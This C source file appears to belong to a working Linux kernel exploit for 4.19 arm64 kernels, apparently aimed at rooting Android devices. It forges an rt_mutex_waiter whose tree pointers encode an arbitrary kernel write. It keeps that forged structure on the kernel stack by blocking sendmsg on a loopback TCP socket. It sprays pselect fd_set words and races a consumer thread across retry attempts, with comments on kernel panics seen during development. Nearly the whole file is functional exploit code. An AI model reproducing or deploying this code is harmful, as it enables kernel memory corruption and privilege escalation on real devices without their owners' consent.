#include "common.h"
#include <netinet/in.h>
#include <arpa/inet.h>

#define PSELECT_ROUTE_ATTEMPTS 8

void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}

uint64_t fdset_get_word(const fd_set *set, int word) {
  const unsigned long *bits = (const unsigned long *)set;
  return bits[word];
}

static int pselect_words_per_set(void) {
  int bits_per_word = (int)(8 * sizeof(unsigned long));
  return (PSELECT_ROUTE_NFDS + bits_per_word - 1) / bits_per_word;
}

static int pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value) {
  if (global_word < 0) {
    return 0;
  }

  int set_idx = global_word / words_per_set;
  int word_idx = global_word % words_per_set;
  switch (set_idx) {
    case 0:
      fdset_put_word(in, word_idx, value);
      return 1;
    case 1:
      fdset_put_word(out, word_idx, value);
      return 1;
    case 2:
      fdset_put_word(ex, word_idx, value);
      return 1;
    default:
      return 0;
  }
}

static void pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, uint64_t value, const char *name) {
  int global_word = PSELECT_WAITER_WORD_SHIFT + waiter_word;
  if (!pselect_put_global_word(
          in, out, ex, words_per_set, global_word, value)) {
    pr_error("pselect cannot place %s waiter_word=%d global_word=%d\n",
             name, waiter_word, global_word);
  }
}

static void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd) {
  int high_read = fcntl(read_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_read < 0) {
    pr_error("pselect F_DUPFD read errno=%d\n", errno);
  }
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      SYSCHK(dup2(high_read, fd));
    }
  }
  close(high_read);
  SYSCHK(dup2(read_fd, PSELECT_ROUTE_NFDS - 1));
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

/* 4.19 struct rt_mutex_waiter (0x50 bytes): rb tree_entry @0, rb pi_tree_entry
 * @0x18, task @0x30, lock @0x38, prio(int) @0x40, deadline @0x48. */
static void prepare_fake_waiter419(unsigned char *b) {
  memset(b, 0, 128);
  uintptr_t target = pselect_write_target();
  uintptr_t value = pselect_write_value();
  uintptr_t parent = value;
  uintptr_t right = 0;
  uintptr_t left = target;

  if (pselect_write_shape() == 1) {
    if (target < 8) {
      pr_error("shape1 target underflow target=%016zx\n", target);
    }
    parent = target - 8;
    right = value;
    left = 0;
  }

  put64(b, 0x00, parent);  /* tree.__rb_parent_color */
  put64(b, 0x08, right);   /* tree.rb_right */
  put64(b, 0x10, left);    /* tree.rb_left  */
  put64(b, 0x18, parent);  /* pi.__rb_parent_color */
  put64(b, 0x20, right);
  put64(b, 0x28, left);
  put64(b, 0x30, fake_task);
  put64(b, 0x38, fake_lock);
  put32(b, 0x40, FAKE_WAITER_PRIO);
  put64(b, 0x48, 0);
}


/* ---- 4.19 blocking stack carrier ---------------------------------------
 * On 4.19 arm64 hardirqs run on the current task's kernel stack (no per-CPU
 * irq stack), so a fake waiter left on the stack while the thread spins in
 * user mode gets clobbered by the next tick (confirmed by the panic:
 * rt_mutex_adjust_prio_chain -> _raw_spin_trylock with lock == NULL).
 * The thread must instead stay asleep inside the syscall that copied the
 * waiter: ___sys_sendmsg copies msg_name into its on-stack sockaddr_storage
 * (stack_top-0x338 == stale rt_mutex_waiter) and then tcp_sendmsg (which
 * ignores msg_name on an established socket) blocks with a full sndbuf.
 */
int make_blocked_tcp_carrier(void) {
  int one = 1;
  int l = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (l < 0) {
    pr_error("carrier socket errno=%d\n", errno);
    return -1;
  }
  struct sockaddr_in a;
  memset(&a, 0, sizeof(a));
  a.sin_family = AF_INET;
  a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  socklen_t sl = sizeof(a);
  if (bind(l, (struct sockaddr *)&a, sizeof(a)) != 0 ||
      listen(l, 1) != 0 ||
      getsockname(l, (struct sockaddr *)&a, &sl) != 0) {
    pr_error("carrier bind/listen errno=%d\n", errno);
    close(l);
    return -1;
  }
  int c = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (c < 0) {
    close(l);
    return -1;
  }
  int sndbuf = 4096;
  setsockopt(c, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  if (connect(c, (struct sockaddr *)&a, sizeof(a)) != 0) {
    pr_error("carrier connect errno=%d\n", errno);
    close(l);
    close(c);
    return -1;
  }
  int s = accept(l, NULL, NULL);
  close(l);
  if (s < 0) {
    close(c);
    return -1;
  }
  int rcvbuf = 4096;
  setsockopt(s, SOL_SOCKET, SO_RCVBUF, &rcvbuf, sizeof(rcvbuf));

  /* Fill the pipe without blocking, then restore blocking mode. */
  int flags = fcntl(c, F_GETFL, 0);
  fcntl(c, F_SETFL, flags | O_NONBLOCK);
  static char fill[4096];
  int sent = 0;
  for (int i = 0; i < 16384; i++) {
    ssize_t n = send(c, fill, sizeof(fill), MSG_DONTWAIT);
    if (n > 0) {
      sent += (int)n;
      continue;
    }
    if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
      break;
    }
    break;
  }
  fcntl(c, F_SETFL, flags & ~O_NONBLOCK);
  (void)one;
  pr_info("carrier tcp loopback ready sndbuf=%d filled=%d\n", sndbuf, sent);
  return c;
}

int carrier_sendmsg_block(int fd, const void *name, size_t namelen) {
  static char sink;
  struct iovec iov;
  iov.iov_base = &sink;
  iov.iov_len = 1;
  struct msghdr mh;
  memset(&mh, 0, sizeof(mh));
  mh.msg_name = (void *)name;
  mh.msg_namelen = namelen;
  mh.msg_iov = &iov;
  mh.msg_iovlen = 1;
  return (int)sendmsg(fd, &mh, 0);
}

/* 1 once @tid is sleeping in the kernel (state S), 0 on timeout. */
int wait_thread_sleeping(int tid, int max_polls) {
  char path[96];
  snprintf(path, sizeof(path), "/proc/self/task/%d/stat", tid);
  int seen = 0;
  for (int i = 0; i < max_polls; i++) {
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
      char buf[512];
      ssize_t n = read(fd, buf, sizeof(buf) - 1);
      close(fd);
      if (n > 0) {
        buf[n] = 0;
        char *rp = strrchr(buf, ')');
        if (rp && rp[1] == ' ' && (rp[2] == 'S' || rp[2] == 'D')) {
          if (++seen >= 2) {
            return 1;
          }
        } else {
          seen = 0;
        }
      }
    }
    usleep(2000);
  }
  return 0;
}

/* Stricter replacement for the consumer-side trigger guard: the waiter is
 * only "ready" when it is (a) sleeping and (b) its current syscall is
 * sendmsg (211).  The only blocking point after ___sys_sendmsg's
 * move_addr_to_kernel(..., &address) is tcp_sendmsg's sk_stream_wait_memory,
 * so this proves the fake waiter bytes are already on the kernel stack at
 * stack_top-0x338 before sched_setattr walks pi_blocked_on. */
int wait_thread_sendmsg_blocked(int tid, int max_polls) {
  char path[96];
  int ok_rounds = 0;
  snprintf(path, sizeof(path), "/proc/self/task/%d/syscall", tid);
  for (int i = 0; i < max_polls; i++) {
    int slept = 0, in_sendmsg = 0;
    char stpath[96];
    snprintf(stpath, sizeof(stpath), "/proc/self/task/%d/stat", tid);
    int fd = open(stpath, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
      char buf[512];
      ssize_t n = read(fd, buf, sizeof(buf) - 1);
      close(fd);
      if (n > 0) {
        buf[n] = 0;
        char *rp = strrchr(buf, ')');
        if (rp && rp[1] == ' ' && (rp[2] == 'S' || rp[2] == 'D'))
          slept = 1;
      }
    }
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
      char sbuf[192];
      ssize_t n = read(fd, sbuf, sizeof(sbuf) - 1);
      close(fd);
      if (n > 0) {
        sbuf[n] = 0;
        if (sbuf[0] != 'r' && sbuf[0] != '-') {
          long nr = strtol(sbuf, NULL, 10);
          if (nr == SYS_sendmsg) in_sendmsg = 1;
        }
      }
    }
    if (slept && in_sendmsg) {
      if (++ok_rounds >= 2) return 1;
    } else {
      ok_rounds = 0;
    }
    usleep(2000);
  }
  return 0;
}

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_task) {
    pr_error("sendmsg route missing page=%016zx lock=%016zx task=%016zx\n",
             page_base, fake_lock, fake_task);
  }

  for (int attempt = 1; attempt <= PSELECT_ROUTE_ATTEMPTS; attempt++) {
    if (attempt != 1) {
      /* retry slots live at k = 40..46 (attempt 2..8), disjoint from the
       * per-write slots k = 0..38 used by pipe.c; never reuse a slot. */
      fake_lock = page_base + SKB_DATA_DELTA + 0x6000 +
                  (uintptr_t)(38 + attempt) * 0x100;
    }

    int fd = make_blocked_tcp_carrier();
    if (fd < 0) {
      pr_error("carrier setup failed attempt=%d\n", attempt);
      return;
    }

    unsigned char waiter[128];
    prepare_fake_waiter419(waiter);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    atomic_store(&main_route_delay_usec, 0);

    /* 4.19 direct route race (same class as the slide route): consumer_thread
     * must not see punch_consume_go before this thread has entered
     * carrier_sendmsg_block().  If the store precedes the pr_info(), the
     * waiter can be caught sleeping inside the stdio write() with the stale
     * pi_blocked_on still pointing at its stack - rt_mutex_adjust_prio_chain
     * then walks garbage and spins forever (observed hang right after this
     * log line, before ksu_load).  Print first, then arm the consumer, then
     * enter sendmsg immediately. */
    pr_info("sendmsg route attempt=%d waiter parked on stack\n", attempt);
    atomic_store(&punch_consume_go, attempt);
    errno = 0;
    int sr = carrier_sendmsg_block(fd, waiter, 0x50);
    int se = errno;

    /* Only reached if sendmsg did not block (error).  On success the
     * consumer sets route_done while we are asleep in tcp_sendmsg. */
    pr_info("sendmsg route attempt=%d returned %d errno=%d calls=%d success=%d\n",
            attempt, sr, se, atomic_load(&consumer_calls),
            atomic_load(&consumer_success));
    close(fd);

    if (atomic_load(&route_done)) {
      return;
    }
  }

  pr_error("sendmsg route exhausted\n");
}
